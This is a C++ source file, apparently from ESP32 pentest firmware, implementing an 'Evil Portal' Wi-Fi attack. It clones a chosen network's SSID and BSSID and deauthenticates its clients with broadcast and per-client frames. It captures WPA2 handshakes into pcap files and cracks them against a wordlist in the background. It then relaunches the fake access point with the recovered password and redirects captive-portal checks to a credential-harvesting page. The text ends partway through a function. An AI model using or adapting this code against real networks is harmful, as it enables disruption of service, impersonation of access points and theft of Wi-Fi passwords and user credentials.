#include "evil_portal.h"
#include "core/config.h"
#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/sd_functions.h"
#include "core/utils.h"
#include "core/wifi/webInterface.h"
#include "core/wifi/wifi_common.h"
#include "deauther.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "wifi_atks.h"
#include "wifi_recover.h"
#include <algorithm>
#include <vector>

static DNSServer &sharedEvilPortalDnsServer() {
    static DNSServer server;
    return server;
}

// ============================================================================
// Evil Portal Auto helpers: promiscuous EAPOL capture (M1/M2/M3/M4 + beacon)
// The RX callback only copies raw frames into fixed slots; the portal loop
// drains them into a pcap file in /BrucePCAP/handshakes/ and starts the
// background cracker as soon as M2 + (M1 or M3) are paired.
// ============================================================================
namespace {

#pragma pack(push, 1)
struct HsPcapGlobalHdr {
    uint32_t magic;
    uint16_t vmaj, vmin;
    int32_t thiszone;
    uint32_t sigfigs, snaplen, network;
};
struct HsPcapRecHdr {
    uint32_t ts_sec, ts_usec, incl_len, orig_len;
};
#pragma pack(pop)

constexpr uint16_t HS_SLOT_MAX = 512;
struct HsSlot {
    uint16_t len = 0;
    uint32_t ts_sec = 0, ts_usec = 0;
    uint8_t data[HS_SLOT_MAX];
};

constexpr uint8_t HS_BIT_M1 = 0x01;
constexpr uint8_t HS_BIT_M2 = 0x02;
constexpr uint8_t HS_BIT_M3 = 0x04;
constexpr uint8_t HS_BIT_M4 = 0x08;
constexpr uint8_t HS_BIT_BEACON = 0x10;

volatile bool g_hsArmed = false;
volatile uint8_t g_hsMask = 0;
uint8_t g_hsTargetBssid[6] = {0};
HsSlot g_hsM1, g_hsM2, g_hsM3, g_hsM4, g_hsBeacon;

// Client MACs seen on the target BSSID (phone etc.) so deauth can be sent
// unicast to them: many modern phones ignore broadcast deauth frames.
constexpr int HS_MAX_CLIENTS = 8;
uint8_t g_hsClients[HS_MAX_CLIENTS][6];
volatile int g_hsClientCount = 0;
volatile uint32_t g_hsDeauthErrors = 0;
volatile bool g_hsDeauthErrLogged = false;
volatile uint32_t g_hsTxBusy = 0;
volatile bool g_hsTxBusyLogged = false;
uint8_t g_hsDeauthCursor = 0;
// Diagnostics: driver TX-done status for raw frames (unicast deauth is ACKed by a
// real station if it is on-channel and accepts the frame).
volatile uint32_t g_hsTxDoneBcOk = 0, g_hsTxDoneBcFail = 0, g_hsTxDoneUcOk = 0, g_hsTxDoneUcFail = 0;
volatile uint32_t g_hsEapolSeen = 0;

void hsTxDoneCb(const esp_80211_tx_info_t *info) {
    if (!info || !info->des_addr) return;
    bool bcast = (info->des_addr[0] & 0x01) != 0;
    if (bcast) {
        if (info->tx_status == WIFI_SEND_SUCCESS) g_hsTxDoneBcOk = g_hsTxDoneBcOk + 1;
        else g_hsTxDoneBcFail = g_hsTxDoneBcFail + 1;
    } else {
        if (info->tx_status == WIFI_SEND_SUCCESS) g_hsTxDoneUcOk = g_hsTxDoneUcOk + 1;
        else g_hsTxDoneUcFail = g_hsTxDoneUcFail + 1;
    }
}

void hsLearnClient(const uint8_t *mac) {
    if (mac == nullptr) return;
    if (mac[0] & 0x01) return; // multicast / broadcast
    if (memcmp(mac, g_hsTargetBssid, 6) == 0) return;
    static const uint8_t zero[6] = {0, 0, 0, 0, 0, 0};
    if (memcmp(mac, zero, 6) == 0) return;
    int n = g_hsClientCount;
    for (int i = 0; i < n; i++) {
        if (memcmp(g_hsClients[i], mac, 6) == 0) return;
    }
    if (n >= HS_MAX_CLIENTS) return;
    memcpy(g_hsClients[n], mac, 6);
    g_hsClientCount = n + 1;
}

String hsMacToHex(const uint8_t *mac) {
    char buf[13];
    snprintf(buf, sizeof(buf), "%02X%02X%02X%02X%02X%02X", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    return String(buf);
}

String hsSanitizeSsid(const String &ssid) {
    String out = "";
    for (size_t i = 0; i < ssid.length() && i < 24; ++i) {
        char c = ssid[i];
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '-' ||
            c == '_' || c == '.')
            out += c;
        else out += '_';
    }
    if (out.isEmpty()) out = "hidden";
    return out;
}

void hsStoreSlot(HsSlot &slot, const uint8_t *p, uint16_t len) {
    if (len > HS_SLOT_MAX) len = HS_SLOT_MAX;
    memcpy(slot.data, p, len);
    uint64_t us = (uint64_t)esp_timer_get_time();
    slot.ts_sec = (uint32_t)(us / 1000000ULL);
    slot.ts_usec = (uint32_t)(us % 1000000ULL);
    slot.len = len;
}

void hsCaptureCallback(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!g_hsArmed || buf == nullptr) return;
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    uint16_t len = pkt->rx_ctrl.sig_len;
    if (len < 36 || len > HS_SLOT_MAX) return;
    const uint8_t *p = pkt->payload;
    uint16_t fc = (uint16_t)(p[0] | (p[1] << 8));
    uint8_t ftype = (fc >> 2) & 0x3;
    uint8_t subtype = (fc >> 4) & 0xF;

    // Diagnostic: count every EAPOL frame seen in the air (any BSSID).
    if (ftype == 2) {
        size_t dhl = 24 + ((fc & 0x0080) ? 2 : 0);
        if ((size_t)len >= dhl + 8 + 4 + 95) {
            const uint8_t *dl = p + dhl;
            if (dl[0] == 0xAA && dl[1] == 0xAA && dl[2] == 0x03 && dl[6] == 0x88 && dl[7] == 0x8E) {
                uint32_t n = g_hsEapolSeen + 1;
                g_hsEapolSeen = n;
                if (n <= 24) {
                    uint16_t ki = (uint16_t)((dl[13] << 8) | dl[14]);
                    Serial.printf(
                        "[PORTAL] EAPOL#%lu ki=0x%04X a1=%02X:%02X:%02X a2=%02X:%02X:%02X a3=%02X:%02X:%02X\n",
                        (unsigned long)n, ki, p[4], p[5], p[6], p[10], p[11], p[12], p[16], p[17], p[18]
                    );
                }
            }
        }
    }

    // Remember which station MACs are active on the target BSSID (data + mgmt
    // except beacons). addr1/addr2 are the on-the-air link addresses.
    if (ftype == 2 || (ftype == 0 && subtype != 8)) {
        const uint8_t *a1 = p + 4;
        const uint8_t *a2 = p + 10;
        bool a1Target = memcmp(a1, g_hsTargetBssid, 6) == 0;
        bool a2Target = memcmp(a2, g_hsTargetBssid, 6) == 0;
        if (a1Target && !a2Target) hsLearnClient(a2);
        else if (a2Target && !a1Target) hsLearnClient(a1);
    }

    // Beacon of the target AP (gives SSID + RSN info to external tools).
    if (ftype == 0 && subtype == 8) {
        if (g_hsMask & HS_BIT_BEACON) return;
        if (memcmp(p + 16, g_hsTargetBssid, 6) != 0) return;
        hsStoreSlot(g_hsBeacon, p, len);
        g_hsMask |= HS_BIT_BEACON;
        return;
    }
    if (ftype != 2) return;
    if (memcmp(p + 4, g_hsTargetBssid, 6) != 0 && memcmp(p + 10, g_hsTargetBssid, 6) != 0 &&
        memcmp(p + 16, g_hsTargetBssid, 6) != 0)
        return;
    size_t hdr_len = 24 + ((fc & 0x0080) ? 2 : 0);
    if ((size_t)len < hdr_len + 8 + 4 + 95) return;
    const uint8_t *llc = p + hdr_len;
    if (!(llc[0] == 0xAA && llc[1] == 0xAA && llc[2] == 0x03 && llc[6] == 0x88 && llc[7] == 0x8E)) return;
    const uint8_t *eapol = llc + 8;
    uint16_t key_info = (uint16_t)((eapol[5] << 8) | eapol[6]);
    bool mic = key_info & 0x0100;
    bool ack = key_info & 0x0080;
    bool install = key_info & 0x0040;
    bool secure = key_info & 0x0200;
    uint8_t bit = 0;
    HsSlot *slot = nullptr;
    if (ack && !mic && !install) {
        bit = HS_BIT_M1;
        slot = &g_hsM1;
    } else if (!ack && mic && !install && !secure) {
        bit = HS_BIT_M2;
        slot = &g_hsM2;
    } else if (ack && mic && install) {
        bit = HS_BIT_M3;
        slot = &g_hsM3;
    } else if (!ack && mic && !install && secure) {
        bit = HS_BIT_M4;
        slot = &g_hsM4;
    }
    if (!bit || (g_hsMask & bit)) return;
    hsStoreSlot(*slot, p, len);
    g_hsMask |= bit;
}

// A pair is usable when M2 (from the STA) is paired with M1 or M3 addressed to the same STA.
bool hsHasUsablePair() {
    uint8_t mask = g_hsMask;
    if (!(mask & HS_BIT_M2)) return false;
    const uint8_t *m2Sta = g_hsM2.data + 10; // addr2 = STA (ToDS)
    if (mask & HS_BIT_M1) {
        if (memcmp(g_hsM1.data + 4, m2Sta, 6) == 0) return true; // addr1 = STA (FromDS)
    }
    if (mask & HS_BIT_M3) {
        if (memcmp(g_hsM3.data + 4, m2Sta, 6) == 0) return true;
    }
    return false;
}

bool hsWriteRecord(File &f, const HsSlot &s) {
    if (s.len == 0) return false;
    HsPcapRecHdr rec;
    rec.ts_sec = s.ts_sec;
    rec.ts_usec = s.ts_usec;
    rec.incl_len = s.len;
    rec.orig_len = s.len;
    if (f.write((const uint8_t *)&rec, sizeof(rec)) != sizeof(rec)) return false;
    if (f.write(s.data, s.len) != s.len) return false;
    return true;
}

// Send one deauth frame with en_sys_seq=true (required once an interface is up)
// and respect the driver's TX-buffer backpressure: esp_wifi_80211_tx() returns
// ESP_ERR_NO_MEM while the small static TX pool is full. Retry briefly, then
// skip the frame and let the caller try again on the next slot instead of
// hammering the pool with bursts (which kept the pool exhausted forever).
bool hsSendDeauthFrame(const uint8_t *frame) {
    for (int attempt = 0; attempt < 4; attempt++) {
        esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, 26, true);
        if (err == ESP_OK) return true;
        if (err != ESP_ERR_NO_MEM) {
            g_hsDeauthErrors = g_hsDeauthErrors + 1;
            if (!g_hsDeauthErrLogged) {
                g_hsDeauthErrLogged = true;
                Serial.printf("[PORTAL] deauth tx failed: %s\n", esp_err_to_name(err));
            }
            return false;
        }
        vTaskDelay(pdMS_TO_TICKS(2));
    }
    g_hsTxBusy = g_hsTxBusy + 1;
    if (!g_hsTxBusyLogged) {
        g_hsTxBusyLogged = true;
        Serial.println("[PORTAL] deauth TX busy (ESP_ERR_NO_MEM), pacing down");
    }
    return false;
}

// Round-robin: slot 0 = broadcast, slots 1..N = unicast to each learned client.
// One frame per call; the caller spaces calls by a slot interval so the TX pool
// can drain between frames.
void hsDeauthStep(const uint8_t *bcastFrame) {
    int n = g_hsClientCount;
    int slots = 1 + n;
    if ((int)g_hsDeauthCursor >= slots) g_hsDeauthCursor = 0;
    uint8_t frame[26];
    memcpy(frame, bcastFrame, 26);
    if (g_hsDeauthCursor > 0) {
        memcpy(&frame[4], g_hsClients[g_hsDeauthCursor - 1], 6); // addr1 = STA
    }
    g_hsDeauthCursor = (uint8_t)((g_hsDeauthCursor + 1) % slots);
    hsSendDeauthFrame(frame);
    deauthThermalGuard();
}

// Look up a previously recovered password for this SSID in /BrucePCAP/recovered.txt.
String hsLookupRecoveredPassword(const String &ssid) {
    FS *fs = nullptr;
    if (!getFsStorage(fs)) return "";
    if (!fs->exists("/BrucePCAP/recovered.txt")) return "";
    File f = fs->open("/BrucePCAP/recovered.txt", FILE_READ);
    if (!f) return "";
    String curSsid = "", line;
    String found = "";
    while (f.available()) {
        line = f.readStringUntil('\n');
        line.trim();
        if (line.startsWith("SSID: ")) {
            curSsid = line.substring(6);
        } else if (line.startsWith("Password: ") && curSsid == ssid) {
            found = line.substring(10);
            found.trim();
        }
    }
    f.close();
    return found;
}

} // namespace

EvilPortal::EvilPortal(
    String tssid, uint8_t channel, bool deauth, bool verifyPwd, bool autoMode, bool backgroundMode,
    String templateFile, bool wifiPage
)
    : apName(tssid), _channel(channel), _deauth(deauth), _verifyPwd(verifyPwd), _autoMode(autoMode),
      _backgroundMode(backgroundMode), _autoTemplateFile(templateFile), _wifiPage(wifiPage), webServer(80),
      _launchTime(millis()) {
    dnsServer = &sharedEvilPortalDnsServer();

    _originalWifiMode = WiFi.getMode();
    _wifiWasConnected = WiFi.isConnected();

    if (!setup()) return;
    cleanlyStopWebUiForWiFiFeature();
    beginAP();
    if (!_backgroundMode) { loop(); }
}

EvilPortal::~EvilPortal() {}

void EvilPortal::CaptiveRequestHandler::handleRequest(AsyncWebServerRequest *request) {
    AsyncResponseStream *response = request->beginResponseStream("text/html");
    String url = request->url();
    if (url == "/") _portal->portalController(request);
    else if (url == "/post") _portal->credsController(request);
    else if (
        url == bruceConfig.evilPortalEndpoints.getCredsEndpoint &&
        bruceConfig.evilPortalEndpoints.allowGetCreds
    )
        request->send(200, "text/html", _portal->creds_GET());
    else if (
        url == bruceConfig.evilPortalEndpoints.setSsidEndpoint && bruceConfig.evilPortalEndpoints.allowSetSsid
    ) {
        if (request->hasArg("ssid")) {
            _portal->apName = request->arg("ssid").c_str();
            request->send(200, "text/html", _portal->ssid_POST());
            _portal->_pendingWifiRestart = true;
        } else {
            request->send(200, "text/html", _portal->ssid_GET());
        }
    } else {
        if (request->args() > 0) _portal->credsController(request);
        else _portal->portalController(request);
    }
}

bool EvilPortal::setup() {
    if (apGateway == IPAddress((uint32_t)0)) {
        if (!apGateway.fromString(bruceConfig.evilPortalGatewayIp)) apGateway = IPAddress(172, 0, 0, 1);
    }

    if (_autoMode) {
        if (_wifiPage && apName.isEmpty()) {
            // Auto Wi-Fi password grabber: scan, let the user pick the target network,
            // then clone it and deauth its clients so they reconnect to our fake AP.
            WiFi.mode(WIFI_MODE_STA);
            WiFi.disconnect();
            vTaskDelay(pdMS_TO_TICKS(100));
            displayTextLine("Scanning WiFi...");
            int n = WiFi.scanNetworks(false, true);
            std::vector<int> order;
            for (int i = 0; i < n; i++) {
                if (WiFi.SSID(i).length() == 0) continue;
                order.push_back(i);
            }
            // strongest first
            std::sort(order.begin(), order.end(), [](int a, int b) { return WiFi.RSSI(a) > WiFi.RSSI(b); });
            // one entry per SSID (keep the strongest BSSID)
            std::vector<int> nets;
            for (int idx : order) {
                bool dup = false;
                for (int u : nets) {
                    if (WiFi.SSID(u) == WiFi.SSID(idx)) {
                        dup = true;
                        break;
                    }
                }
                if (!dup) nets.push_back(idx);
            }
            if (nets.empty()) {
                WiFi.scanDelete();
                apName = "Free Wifi";
                _deauth = false;
                _autoPhase = 2;
                Serial.println("[PORTAL] Auto scan found no AP, deauth disabled");
            } else {
                bool picked = false;
                int pickedIdx = -1;
                int pickedRssi = -1000;
                options.clear();
                for (int idx : nets) {
                    String ssid = WiFi.SSID(idx);
                    int rssi = WiFi.RSSI(idx);
                    int ch = WiFi.channel(idx);
                    bool open = (WiFi.encryptionType(idx) == WIFI_AUTH_OPEN);
                    String label = String(open ? "" : "#") + ssid + " " + String(rssi) + " ch" + String(ch);
                    options.push_back({label.c_str(), [&picked, &pickedIdx, &pickedRssi, idx, rssi]() {
                                           picked = true;
                                           pickedIdx = idx;
                                           pickedRssi = rssi;
                                       }});
                }
                int sel = loopOptions(options);
                options.clear();
                if (sel < 0 || !picked || pickedIdx < 0) {
                    WiFi.scanDelete();
                    Serial.println("[PORTAL] Auto cancelled by user");
                    return false;
                }
                apName = WiFi.SSID(pickedIdx);
                _channel = WiFi.channel(pickedIdx);
                memset(&ap_record, 0, sizeof(ap_record));
                memcpy(ap_record.bssid, WiFi.BSSID(pickedIdx), 6);
                memcpy(_targetBssid, WiFi.BSSID(pickedIdx), 6);
                _autoClone = true;
                WiFi.scanDelete();
                memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
                wsl_bypasser_send_raw_frame(&ap_record, _channel);
                // Built-in top-1000 wordlist must exist for the background cracker.
                wifi_recover_ensure_default_wordlist();
                // If this network was already cracked before, go straight to WPA2 clone.
                String knownPw = hsLookupRecoveredPassword(apName);
                if (knownPw.length() >= 8 && knownPw.length() <= 63) {
                    _apPassword = knownPw;
                    _autoPhase = 2;
                    Serial.printf("[PORTAL] Reusing recovered password for '%s'\n", apName.c_str());
                } else {
                    _autoPhase = 0; // capture handshake first
                }
                Serial.printf(
                    "[PORTAL] Auto clone SSID '%s' ch%d rssi%d bssid=%s phase=%d\n", apName.c_str(), _channel,
                    pickedRssi, hsMacToHex(_targetBssid).c_str(), _autoPhase
                );
            }
        }
        if (apName.isEmpty()) apName = "Free Wifi";
        if (!_autoTemplateFile.isEmpty() && loadCustomHtmlFromPath(_autoTemplateFile)) { return true; }
        if (_wifiPage || apName.indexOf("router") != -1 || apName.indexOf("update") != -1 ||
            apName.indexOf("firmware") != -1 || _verifyPwd) {
            loadDefaultHtml_one();
        } else {
            loadDefaultHtml();
        }
        return true;
    }

    options = {
        {"Custom Html", [this]() { loadCustomHtml(); }}
    };
    addOptionToMainMenu();

    if (!_verifyPwd) {
        options.insert(options.begin(), {"Default", [this]() { loadDefaultHtml(); }});
    } else {
        options.insert(options.begin(), {"Default", [this]() { loadDefaultHtml_one(); }});
    }

    loopOptions(options);
    if (returnToMenu) return false;

    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
    wsl_bypasser_send_raw_frame(&ap_record, _channel);

    if (apName.isEmpty()) {
        if (bruceConfig.evilWifiNames.empty()) {
            apName_from_keyboard();
        } else {
            options = {
                {"Custom Wifi", [this]() { apName_from_keyboard(); }}
            };
            for (const auto &_wifi : bruceConfig.evilWifiNames) {
                options.emplace_back(_wifi.c_str(), [this, _wifi]() { this->apName = _wifi; });
            }
            loopOptions(options);
        }
    }

    options = {
        {"Default",
         [this]() {
             if (!apGateway.fromString(bruceConfig.evilPortalGatewayIp)) apGateway = IPAddress(172, 0, 0, 1);
         }                                                                 },
        {"172.0.0.1",   [this]() { apGateway = IPAddress(172, 0, 0, 1); }  },
        {"192.168.4.1", [this]() { apGateway = IPAddress(192, 168, 4, 1); }},
    };

    loopOptions(options);

    Serial.println("Evil Portal output file: " + outputFile);
    return true;
}

void EvilPortal::beginAP() {
    if (!_backgroundMode) {
#ifdef MONOCHROME_DISPLAY
        tft.fillScreen(bruceConfig.bgColor);
        drawStatusBar();
        tft.fillRect(0, 13, tftWidth, 16, bruceConfig.bgColor);
        tft.setTextSizeXY(1, 2);
        tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
        tft.drawString("EVIL PORTAL", 3, 13, 1);
        tft.setTextSize(FP);
        tft.drawString("Starting AP...", 4, 39, 1);
#else
        drawMainBorderWithTitle("EVIL PORTAL");
        displayTextLine("Starting...");
#endif
    }
    if (_verifyPwd) WiFi.mode(WIFI_MODE_APSTA);
    else WiFi.mode(WIFI_MODE_AP);
    applyApIdentity();

    if (!WiFi.softAPConfig(apGateway, apGateway, IPAddress(255, 255, 255, 0))) {
        Serial.println("[PORTAL] softAPConfig failed");
    }
    const char *apPass = _apPassword.length() ? _apPassword.c_str() : emptyString.c_str();
    if (!WiFi.softAP(apName, apPass, _channel)) {
        Serial.printf("[PORTAL] softAP failed for SSID '%s' on ch%d\n", apName.c_str(), _channel);
    }
    wifiConnected = true;

    int tmp = millis();
    while (millis() - tmp < 3000) yield();

    setupRoutes();
    dnsServer->start(53, "*", WiFi.softAPIP());
    webServer.begin();

    if (_autoClone && _autoPhase == 0) { startHandshakeCapture(); }
}

void EvilPortal::startHandshakeCapture() {
    FS *fs = nullptr;
    if (!getFsStorage(fs)) {
        Serial.println("[PORTAL] No FS for handshake capture");
        _autoPhase = 2;
        return;
    }
    if (!fs->exists("/BrucePCAP")) fs->mkdir("/BrucePCAP");
    if (!fs->exists("/BrucePCAP/handshakes")) fs->mkdir("/BrucePCAP/handshakes");
    _hsPcapPath = "/BrucePCAP/handshakes/HS_" + hsMacToHex(_targetBssid) + "_" + hsSanitizeSsid(apName) + ".pcap";
    _hsFile = fs->open(_hsPcapPath, FILE_WRITE);
    if (!_hsFile) {
        Serial.println("[PORTAL] Cannot open pcap for writing");
        _autoPhase = 2;
        return;
    }
    HsPcapGlobalHdr gh;
    gh.magic = 0xa1b2c3d4;
    gh.vmaj = 2;
    gh.vmin = 4;
    gh.thiszone = 0;
    gh.sigfigs = 0;
    gh.snaplen = 65535;
    gh.network = 105; // LINKTYPE_IEEE802_11
    _hsFile.write((const uint8_t *)&gh, sizeof(gh));
    _hsFileOpen = true;
    _hsWrittenMask = 0;
    _hsComplete = false;
    g_hsM1.len = g_hsM2.len = g_hsM3.len = g_hsM4.len = g_hsBeacon.len = 0;
    memcpy(g_hsTargetBssid, _targetBssid, 6);
    g_hsClientCount = 0;
    g_hsDeauthErrors = 0;
    g_hsDeauthErrLogged = false;
    g_hsTxBusy = 0;
    g_hsTxBusyLogged = false;
    g_hsDeauthCursor = 0;
    g_hsTxDoneBcOk = g_hsTxDoneBcFail = g_hsTxDoneUcOk = g_hsTxDoneUcFail = 0;
    g_hsEapolSeen = 0;
    g_hsMask = 0;
    g_hsArmed = true;
    esp_wifi_register_80211_tx_cb(hsTxDoneCb);
    esp_wifi_set_promiscuous_rx_cb(hsCaptureCallback);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(_channel, WIFI_SECOND_CHAN_NONE);
    _hsListening = true;
    Serial.printf(
        "[PORTAL] HS capture armed ch%d bssid=%s file=%s\n", _channel, hsMacToHex(_targetBssid).c_str(),
        _hsPcapPath.c_str()
    );
}

void EvilPortal::stopHandshakeCapture(bool keepFile) {
    g_hsArmed = false;
    if (_hsListening) {
        esp_wifi_register_80211_tx_cb(nullptr);
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(nullptr);
        _hsListening = false;
    }
    if (_hsFileOpen) {
        _hsFile.close();
        _hsFileOpen = false;
    }
    if (!keepFile && _hsPcapPath.length()) {
        FS *fs = nullptr;
        if (getFsStorage(fs)) fs->remove(_hsPcapPath);
    }
}

void EvilPortal::processHandshakeCapture() {
    if (!_hsFileOpen) return;
    // The RX callback runs in the Wi-Fi task and can add slots at any moment
    // (e.g. M2/M3 arriving while we are writing M1), so drain until every bit
    // currently in g_hsMask is actually on disk before declaring the capture done.
    for (int pass = 0; pass < 4; pass++) {
        uint8_t pending = g_hsMask & ~_hsWrittenMask;
        if (!pending) break;
        // Write in a stable order: beacon, M1, M2, M3, M4.
        if ((pending & HS_BIT_BEACON) && hsWriteRecord(_hsFile, g_hsBeacon)) _hsWrittenMask |= HS_BIT_BEACON;
        if ((pending & HS_BIT_M1) && hsWriteRecord(_hsFile, g_hsM1)) _hsWrittenMask |= HS_BIT_M1;
        if ((pending & HS_BIT_M2) && hsWriteRecord(_hsFile, g_hsM2)) _hsWrittenMask |= HS_BIT_M2;
        if ((pending & HS_BIT_M3) && hsWriteRecord(_hsFile, g_hsM3)) _hsWrittenMask |= HS_BIT_M3;
        if ((pending & HS_BIT_M4) && hsWriteRecord(_hsFile, g_hsM4)) _hsWrittenMask |= HS_BIT_M4;
        _hsFile.flush();
    }
    uint8_t written = _hsWrittenMask;
    if ((g_hsMask & ~written) == 0 && hsHasUsablePair()) {
        _hsComplete = true;
        Serial.printf(
            "[PORTAL] HS captured mask=0x%02X written=0x%02X file=%s\n", (unsigned)g_hsMask, (unsigned)written,
            _hsPcapPath.c_str()
        );
    }
}

void EvilPortal::startBackgroundCrack() {
    FS *fs = nullptr;
    if (!getFsStorage(fs)) {
        _autoPhase = 2;
        return;
    }
    if (!fs->exists("/wordlists/default.txt")) wifi_recover_ensure_default_wordlist();
    if (!wifi_crack_start_bg("/wordlists/default.txt", _hsPcapPath.c_str(), apName.c_str())) {
        _crackMsg = String(wifi_crack_error_bg());
        Serial.printf("[PORTAL] BG crack failed to start: %s\n", _crackMsg.c_str());
        _autoPhase = 2;
        return;
    }
    _lastCrackPoll = 0;
    Serial.printf("[PORTAL] BG crack started for '%s' (%s)\n", apName.c_str(), _hsPcapPath.c_str());
}

void EvilPortal::pollBackgroundCrack() {
    int att = 0, total = 0;
    float rate = 0.0f;
    wr_crack_status_t st = wifi_crack_poll_bg(&att, &total, &rate);
    _crackAttempts = att;
    _crackTotal = total;
    _crackRate = rate;
    if (st == WR_CRACK_RUNNING || st == WR_CRACK_IDLE) return;

    _autoPhase = 2;
    if (st == WR_CRACK_FOUND) {
        String pw = String(wifi_crack_found_password_bg());
        Serial.printf("[PORTAL] CRACKED '%s' -> '%s' tries=%d\n", apName.c_str(), pw.c_str(), att);
        if (pw.length() >= 8 && pw.length() <= 63) {
            _apPassword = pw;
            // Reconfigure our AP as WPA2 with the real password so the phone auto-connects.
            restartWiFi(false);
            drawInfoPopup("PASSWORD!", "SSID: " + apName + "\n" + pw, 10000);
        } else {
            drawInfoPopup("NO MATCH", "Bad password result", 3000);
        }
    } else {
        if (st == WR_CRACK_NO_MATCH) _crackMsg = "Not in wordlist";
        else if (st == WR_CRACK_ABORTED) _crackMsg = "Crack aborted";
        else _crackMsg = "Crack error";
        Serial.printf("[PORTAL] BG crack ended st=%d tries=%d\n", (int)st, att);
        drawInfoPopup("NO MATCH", _crackMsg + "\nOpen portal mode", 3000);
    }
}

void EvilPortal::setupRoutes() {
    webServer.on("/generate_204", HTTP_GET, [this](AsyncWebServerRequest *request) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
        request->send(response);
    });

    webServer.on("/gen_204", HTTP_GET, [this](AsyncWebServerRequest *request) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
        request->send(response);
    });

    webServer.on("/hotspot-detect.html", HTTP_GET, [this](AsyncWebServerRequest *request) {
        request->send(
            200,
            "text/html",
            "<html><head><meta http-equiv=\"refresh\" content=\"0;url=http://" + WiFi.softAPIP().toString() +
                "\"></head><body></body></html>"
        );
    });

    webServer.on("/library/test/success.html", HTTP_GET, [this](AsyncWebServerRequest *request) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
        request->send(response);
    });

    webServer.on("/ncsi.txt", HTTP_GET, [this](AsyncWebServerRequest *request) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
        request->send(response);
    });

    webServer.on("/connecttest.txt", HTTP_GET, [this](AsyncWebServerRequest *request) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
        request->send(response);
    });

    webServer.on("/redirect", HTTP_GET, [this](AsyncWebServerRequest *request) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
        request->send(response);
    });

    webServer.on("/success.txt", HTTP_GET, [this](AsyncWebServerRequest *request) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
        request->send(response);
    });

    webServer.on("/canonical.html", HTTP_GET, [this](AsyncWebServerRequest *request) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
        request->send(response);
    });

    webServer.on("/fwlink", HTTP_GET, [this](AsyncWebServerRequest *request) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
        request->send(response);
    });

    webServer.on("/detectportal.firefox.com/success.txt", HTTP_GET, [this](AsyncWebServerRequest *request) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
        request->send(response);
    });

    webServer.on("/client.msftconnecttest.com/redirect", HTTP_GET, [this](AsyncWebServerRequest *request) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
        request->send(response);
    });

    webServer.on("/", [this](AsyncWebServerRequest *request) { portalController(request); });
    webServer.on("/post", [this](AsyncWebServerRequest *request) { credsController(request); });

    if (bruceConfig.evilPortalEndpoints.allowGetCreds) {
        webServer.on(
            bruceConfig.evilPortalEndpoints.getCredsEndpoint.c_str(),
            [this](AsyncWebServerRequest *request) { request->send(200, "text/html", creds_GET()); }
        );
    }
    if (bruceConfig.evilPortalEndpoints.allowSetSsid) {
        webServer.on(
            bruceConfig.evilPortalEndpoints.setSsidEndpoint.c_str(), [this](AsyncWebServerRequest *request) {
                if (request->hasArg("ssid")) {
                    apName = request->arg("ssid").c_str();
                    request->send(200, "text/html", ssid_POST());
                    _pendingWifiRestart = true;
                } else {
                    request->send(200, "text/html", ssid_GET());
                }
            }
        );
    }

    webServer.onNotFound([this](AsyncWebServerRequest *request) {
        String url = request->url();
        if (url.indexOf("detectportal") != -1 || url.indexOf("connecttest") != -1 ||
            url.indexOf("success") != -1 || url.indexOf("generate") != -1 ||
            url.indexOf("msftconnecttest") != -1 || url.indexOf("clients3.google.com") != -1 ||
            url.indexOf("ncsi") != -1 || url.indexOf("nmcheck") != -1 || url.indexOf("gnome") != -1 ||
            url.indexOf("ubuntu") != -1 || url.indexOf("canonical") != -1 ||
            url.indexOf("networkcheck") != -1 || url.indexOf("hotspot") != -1) {
            AsyncWebServerResponse *response = request->beginResponse(302);
            response->addHeader("Location", "http://" + WiFi.softAPIP().toString() + "/");
            request->send(response);
        } else if (request->args() > 0) {
            credsController(request);
        } else {
            portalController(request);
        }
    });

    _captiveHandler = new CaptiveRequestHandler(this);
    webServer.addHandler(_captiveHandler).setFilter(ON_AP_FILTER);
    _routesReady = true;
}

// Apply the AP MAC used on air (call after WiFi.mode(...), before WiFi.softAP()).
//  - Auto clone: always impersonate the target BSSID, so the real device MAC is
//    never exposed and clients see the same BSSID they were deauthenticated from.
//  - Other portals: random locally-administered MAC when Anon Attacks is ON.
//  - APSTA (password verify): the STA MAC must differ from the AP MAC, so it is
//    randomised too in anon mode (it would otherwise leak the real MAC to the AP).
void EvilPortal::applyApIdentity() {
    bool hasTarget = (_targetBssid[0] | _targetBssid[1] | _targetBssid[2] | _targetBssid[3] |
                      _targetBssid[4] | _targetBssid[5]) != 0;
    if (_autoClone && hasTarget) {
